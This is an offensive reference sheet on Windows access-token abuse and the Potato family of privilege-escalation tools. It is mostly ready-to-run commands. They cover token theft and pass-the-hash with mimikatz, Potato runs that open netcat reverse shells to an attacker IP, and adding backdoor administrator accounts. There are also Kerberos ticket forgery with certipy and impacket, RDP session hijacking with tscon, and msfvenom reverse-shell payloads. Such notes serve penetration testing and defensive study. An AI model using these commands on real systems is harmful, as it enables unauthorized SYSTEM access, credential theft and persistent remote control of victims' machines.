# Windows Access Tokens & Potato Attacks

A Windows access token defines a process or thread's security context (user SID, group SIDs, integrity level, and privileges). Most non-memory-corruption privilege escalation on Windows involves enabling a privilege already held, coercing a `SYSTEM` client onto a controlled named pipe/RPC endpoint (`Potato` attacks), or duplicating an existing elevated token.

---

## 1. Token Fundamentals & Manipulation Taxonomy (`T1134`)

```text
Access Token
├── Primary Token       -> Assigned at process creation (one per process)
└── Impersonation Token -> Attached to a thread to act on a client's behalf
    ├── SecurityAnonymous       (no impersonation)
    ├── SecurityIdentification  (inspect identity only)
    ├── SecurityImpersonation   (act locally as client — required by Potatoes)
    └── SecurityDelegation      (act locally & across network hops)
```

| Primitive | Mechanism | Key Requirement & Artifact |
|---|---|---|
| **Token Privilege Enable** | Unlock `Disabled` privilege in own token (`AdjustTokenPrivileges` / `Enable-Privilege`) | Privilege already present in `whoami /priv` (no escalation, unlocks capability) |
| **Token Duplication** | `DuplicateTokenEx` -> `ImpersonateLoggedOnUser` / `CreateProcessWithTokenW` (`TokenPlayer`, `elevate uac-token-duplication`) | Elevated handle or medium-IL split token; if `CreateProcessWithTokenW` errors (`1314`), use `CreateProcessAsUserW` (`SeAssignPrimaryTokenPrivilege`) |
| **Token Theft** | `OpenProcess` -> `OpenProcessToken(TOKEN_DUPLICATE)` -> `DuplicateTokenEx` (`steal_token <PID>`, `incognito`, `token::elevate`) | Local admin + `SeDebugPrivilege` |
| **MakeToken / NetOnly** | New logon session for outbound network auth only (`make_token`, `runas /netonly`, `Rubeus createnetonly`) | Valid credentials; local `whoami` unchanged (Event `4624` Logon Type `9`) |
| **Pass-the-Token** | Reuse stolen token handles, NT hashes (`sekurlsa::pth` / `pth`), or `.kirbi` tickets (`Rubeus ptt` / `kerberos_ticket_use`) | Captured credential/token material |

```powershell
# PowerSploit / Seatbelt token enumeration & enabling disabled privileges
whoami /priv
Get-ProcessTokenGroup
Get-ProcessTokenPrivilege | Where-Object { $_.TokenPrivilege -match 'SeImpersonate' }
.\Seatbelt.exe TokenPrivileges

Import-Module .\Enable-Privilege.ps1
Enable-Privilege SeDebugPrivilege
```

```cmd
:: UAC bypass via Token Duplication (TokenPlayer) & network-only token (Rubeus / runas)
.\TokenPlayer.exe --pwnuac --prog "C:\Windows\System32\cmd.exe"
runas /netonly /user:<NETBIOS>\<USERNAME> cmd.exe
.\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:<DOMAIN> /username:<USERNAME> /password:<PASSWORD>
.\mimikatz.exe "sekurlsa::pth /user:Administrator /domain:<DOMAIN> /ntlm:<NT_HASH> /run:cmd.exe" exit
```

```text
# Meterpreter Incognito / Cobalt Strike token theft & network tokens
load incognito
list_tokens -u
impersonate_token "<DOMAIN>\\<USERNAME>"
steal_token <SYSTEM_PID>
rev2self
```

---

## 2. Privilege -> Attack Map

Check `whoami /priv` first—a privilege listed as **`Disabled`** must be enabled (`AdjustTokenPrivileges` / `Enable-Privilege.ps1`) before API calls succeed (`ERROR_PRIVILEGE_NOT_HELD`).

| Privilege | Default Holders / Meaning | Exploitation Path |
|---|---|---|
| `SeImpersonatePrivilege` | `IIS APPPOOL\*`, `NETWORK SERVICE`, `LOCAL SERVICE`, SQL Server | Potato family -> `NT AUTHORITY\SYSTEM` |
| `SeAssignPrimaryTokenPrivilege` | Service accounts (`CreateProcessAsUser`) | `GodPotato` / `JuicyPotato` (`-t *`) -> `SYSTEM` |
| `SeDebugPrivilege` | Local Admins | LSASS dump (`procdump`/`comsvcs.dll`) or `steal_token` on `winlogon.exe` / `lsass.exe` |
| `SeCreateTokenPrivilege` | Rare service accounts (`NtCreateToken` / `ZwCreateToken`) | Forge arbitrary `SYSTEM` / Domain Admin token directly |
| `SeTakeOwnershipPrivilege` | Admins / delegated operators | `takeown` + `icacls` on `utilman.exe`, services, or SAM |
| `SeBackupPrivilege` | `Backup Operators` | `robocopy /B` or `reg save` / `Copy-FileSeBackupPrivilege` -> SAM/`SYSTEM`/`NTDS.dit` |
| `SeRestorePrivilege` | `Backup Operators` | Overwrite protected binaries/DLLs in `System32` ignoring ACLs |
| `SeLoadDriverPrivilege` | `Print Operators` (legacy) / delegated | `eoploaddriver.exe` + vulnerable signed driver (`Capcom.sys` / BYOVD) |
| `SeManageVolumePrivilege` | Delegated storage admins | Raw disk read to copy locked `NTDS.dit` / `SAM` |

---

## 3. Potato Attacks & Named Pipe Impersonation

Potato tools create a controlled listener (Named Pipe, DCOM/OXID, RPC, or HTTP), coerce a `SYSTEM` service into authenticating to it, call `ImpersonateNamedPipeClient()` + `DuplicateTokenEx()`, and launch a payload as `NT AUTHORITY\SYSTEM`.

```cmd
:: Pre-flight checks before selecting a Potato binary
whoami /priv | findstr /i "SeImpersonate SeAssignPrimary"
systeminfo | findstr /i "OS Name OS Version"
sc query spooler
sc query AppXSvc
sc query RasMan
```

### Decision Flow (with Prerequisites)

```text
1. Is SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege present?
   ├── NO  ──▶ Do NOT run standard Potatoes (they require SeImpersonate/SeAssignPrimaryToken).
   │           ├── Unpatched pre-Jan 2023 (pre-KB5022282)? -> LocalPotato (CVE-2023-21746)
   │           └── Domain-joined + Rubeus tgtdeleg + vulnerable ADCS template? -> CertPotato (ADCS chain, not a pipe potato)
   └── YES ──▶ Select by OS & service state:
               ├── Win 7 / 2008 / 2012 / ≤1803 ──▶ JuicyPotato (matching CLSID) / RottenPotato (historical)
               ├── Win 10 ≥1809 / 2019 / 2022 / Win 11
               │   ├── GodPotato      (default first choice — RPC reflection, no Spooler needed)
               │   ├── PrintSpoofer   (if Print Spooler is RUNNING)
               │   ├── SigmaPotato    (Server 2022 / Win 11 RPC fallback)
               │   ├── EfsPotato / PetitPotato  (MS-EFSR fallback if Spooler stopped)
               │   ├── PrintNotifyPotato / RasManPotato / AppxPotato (service-specific fallbacks; AppxPotato = Desktop only)
               │   ├── JuicyPotatoNG  (DCOM Kerberos / LogonUser type 9)
               │   ├── RoguePotato    (requires attacker->target or target->attacker TCP 135 + socat)
               │   └── SweetPotato / MultiPotato (multi-trigger bundle)
               └── Already SYSTEM + other active user sessions (`query session`)? -> RemotePotato0 (lateral hash/relay theft)
```

### Potato Compatibility & Prerequisites Matrix

| Tool | Coercion Vector | Target OS / Build & Specific Prerequisites |
|---|---|---|
| **GodPotato** | RPC NTLM reflection | Server 2012–2022, Win 8–11 (`SeImpersonate`, RPC + NTLM enabled, no Spooler needed) |
| **PrintSpoofer** | Named Pipe + Print Spooler | Win 10 / 11, Server 2016–2022 (`SeImpersonate`, `Spooler` service RUNNING) |
| **JuicyPotatoNG** | COM / Kerberos Logon Type 9 | Win 10 1809+, Win 11, Server 2019/2022 (`SeImpersonate`) |
| **SweetPotato** | Multi (`DCOM`, `EfsRpc`, `PrintSpoofer`, `WinRM`) | Win 7–11, Server 2008–2022 (`SeImpersonate`; depends on enabled trigger) |
| **RoguePotato** | Fake OXID resolver (`TCP 135`) | Win 10 1809+, Server 2019+ (`SeImpersonate` + outbound `TCP 135` to attacker `socat`) |
| **EfsPotato / SharpEfsPotato / PetitPotato** | `MS-EFSR` RPC (`EfsRpc`) | Win 10+, Server 2016+ (`SeImpersonate`, EFS RPC reachable; Spooler not needed) |
| **PrintNotifyPotato** | Print Notify RPC | Win 10+, Server 2016+ (`SeImpersonate`, PrintNotify COM/RPC available) |
| **RasManPotato** | RasMan RPC | Win 10+, Server 2016+ (`SeImpersonate`, `RasMan` running; works if Spooler & EFS disabled) |
| **AppxPotato** | `AppXSvc` Deployment Service | Win 10 / 11 Desktop editions (`SeImpersonate`; `AppXSvc` disabled on Server) |
| **SigmaPotato** | Modern RPC reflection | Win 11, Server 2022 (`SeImpersonate`) |
| **GenericPotato** | Configurable HTTP or named-pipe listener | A harness, not a universal escalation; outcome depends on a compatible coercion path and privileged client |
| **CoercedPotato** | RPC coercion families (including EFSRPC / RPRN) | Coercion alone does not grant a token; impact depends on the reachable service and authentication path |
| **MultiPotato / CandyPotato / BravePotato / DeadPotato** | Multi-trigger / DCOM / Task Scheduler | OS/service dependent (`SeImpersonate`) |
| **HotPotato** | NBNS/WPAD spoofing and HTTP-to-SMB NTLM relay | Historical; patched by MS16-075 and not a modern Windows option |
| **RottenPotato** | DCOM/RPC activation and token impersonation | Legacy; superseded on current Windows builds |
| **LonelyPotato** | Deprecated RottenPotato-derived approach | Historical reference only; prefer maintained, version-appropriate mitigations and tooling |
| **JuicyPotato** | COM activation with a CLSID | Legacy only: older Windows builds (generally pre-Windows 10 1809 / Server 2019); compatibility depends on build and service configuration |
| **CertPotato** | Kerberos delegation and AD CS certificate abuse | Domain-level AD CS chain, not local pipe impersonation; see [AD CS templates](../ad/adcs-templates.md) and [AD CS relay](../ad/adcs-relay-and-ca.md) |
| **LocalPotato (`CVE-2023-21746`)** | Storage Broker COM NTLM reflection | **Unpatched pre-Jan 2023 (`pre-KB5022282`)**; no `SeImpersonate` needed |
| **ADCSCoercePotato** | Coerce machine -> ADCS HTTP | Domain-joined with unpatched ADCS HTTP Web Enrollment (`ESC8` precondition + `SeImpersonate`) |
| **RemotePotato0** | Cross-session DCOM NTLM capture | Requires elevated/SYSTEM + another active user session + outbound `TCP 135` to `socat` |

These names cover different mechanisms and are not interchangeable. Build, patch level, service state, domain configuration, and available privileges determine whether a technique is applicable; treat legacy tools as historical context, not a compatibility guarantee.

### Common Commands

#### JuicyPotato (Pre-2019)

```cmd
.\JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotato.exe -l 1337 -p C:\shell.exe -c {e60687f7-01a1-40aa-86ac-db1cbf673334} -t *
```

#### SweetPotato

```cmd
.\SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
.\SweetPotato.exe -p cmd.exe -e EfsRpc
```

#### PrintSpoofer

```cmd
.\PrintSpoofer.exe -i -c cmd.exe
.\PrintSpoofer.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### RoguePotato

```bash
# On attacker machine
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

```cmd
.\RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c net user <USERNAME> <PASSWORD> /add" -l 9999
```

#### GenericPotato

```cmd
.\GenericPotato.exe -e HTTP -l 8000
.\GenericPotato.exe -e NamedPipe -l 9999
```

#### JuicyPotatoNG

```cmd
.\JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t *
.\JuicyPotatoNG.exe -p C:\Windows\System32\powershell.exe -t * -l 1337
```

#### GodPotato

```cmd
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "cmd /c net user <USERNAME> <PASSWORD> /add && net localgroup administrators <USERNAME> /add"
.\GodPotato.exe -cmd "cmd /c nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### CoercedPotato

```cmd
.\CoercedPotato.exe -c whoami
.\CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

#### CertPotato (ADCS)

```cmd
.\Rubeus.exe tgtdeleg /nowrap
```

```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache

certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain '<DOMAIN>' -domain-sid <SID> -spn 'cifs/<TARGET_HOST>' -nthash <NT_HASH> '<USERNAME>'
```

#### Troubleshooting Potatoes

| Symptom | Cause | Fix |
|---|---|---|
| `CreateNamedPipe failed` (`PrintSpoofer`) | `Spooler` service stopped | Switch to `GodPotato`, `PrintNotifyPotato`, or `EfsPotato` |
| `CoCreateInstance failed` (`GodPotato`) | NTLM disabled or RPC blocked | Try `PrintSpoofer` or `SigmaPotato` |
| `RoguePotato` hangs | Target -> attacker `TCP 135` firewalled | Use local-only `GodPotato` / `EfsPotato` |
| `JuicyPotato` exits silently | Patched (`>=1809`/`2019`) or wrong CLSID | Test other CLSIDs or switch to `PrintSpoofer` / `GodPotato` |
| `LocalPotato` fails | Target patched (`KB5022282+`) | Pivot to non-token PrivEsc or service account |
| `AppxPotato` fails on Server | `AppXSvc` absent on Server SKUs | Use `GodPotato` / `RasManPotato` |

#### `CertPotato` (AD CS Chain, Not Local Pipe Impersonation)

This is a domain-level Kerberos and AD CS technique, not a local Potato variant. Use the read-only CA availability check above; for AD CS prerequisites and defensive context, see [AD CS templates](../ad/adcs-templates.md) and [AD CS relay](../ad/adcs-relay-and-ca.md).

---

## 4. Post-Admin Token & Session Escalation

### `SYSTEM` & `TrustedInstaller` Token Theft

Jumping from Local Administrator to `NT SERVICE\TrustedInstaller` is a **two-hop** flow because non-`SYSTEM` callers only hold `TOKEN_QUERY` on `TrustedInstaller.exe`. You must first elevate to `SYSTEM` (e.g., via `SeDebugPrivilege` stealing `winlogon.exe`'s token or `PsExec64 -s`), start `TrustedInstaller`, and then duplicate `TrustedInstaller.exe`'s primary token.

```cmd
:: Step 1: Elevate Admin -> SYSTEM (Meterpreter: steal_token <winlogon_PID>; or PsExec64)
tasklist /v | findstr "SYSTEM"
PsExec64.exe -i -s -d "C:\Windows\System32\cmd.exe"

:: Step 2: Start TrustedInstaller service and spawn TrustedInstaller shell (NSudoLC)
sc start TrustedInstaller
NSudoLC.exe -U:T -P:E cmd.exe
```

```powershell
# PowerSploit alternative (run process or impersonate logged-on user)
Import-Module .\Invoke-TokenManipulation.ps1
Invoke-TokenManipulation -Enumerate
Invoke-TokenManipulation -Username '<NETBIOS>\Administrator' -CreateProcess 'cmd.exe'
```

### RDP Session Hijacking (`tscon.exe` / `T1563.002`)

From a `NT AUTHORITY\SYSTEM` context, `tscon.exe` attaches any active or disconnected RDP session (including a cached Domain Admin session) without prompting for a password. Note that live victims are disconnected immediately (`Event IDs 4778 / 4779` + `tscon.exe` under `SYSTEM`).

```cmd
:: 1. List RDP sessions (find target ID and your destination session name)
query user
qwinsta

:: 2. From SYSTEM (or temporary SYSTEM service), attach session ID
tscon.exe <TARGET_SESSION_ID> /dest:<YOUR_SESSION_NAME>
sc create sesshijack binpath= "cmd.exe /k tscon <TARGET_SESSION_ID> /dest:rdp-tcp#1"
net start sesshijack

:: SharpRDPHijack (automates SYSTEM impersonation + session attach)
SharpRDPHijack.exe --tsquery=<TARGET_HOST>
SharpRDPHijack.exe --session=<TARGET_SESSION_ID> --console
```

---

## 5. Payload Reference for Potatoes

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/adduser USER=<BACKDOOR_USER> PASS='<PASSWORD>' -f exe -o adduser.exe
echo -n '<PS_ONE_LINER>' | iconv -t UTF-16LE | base64 -w 0
```
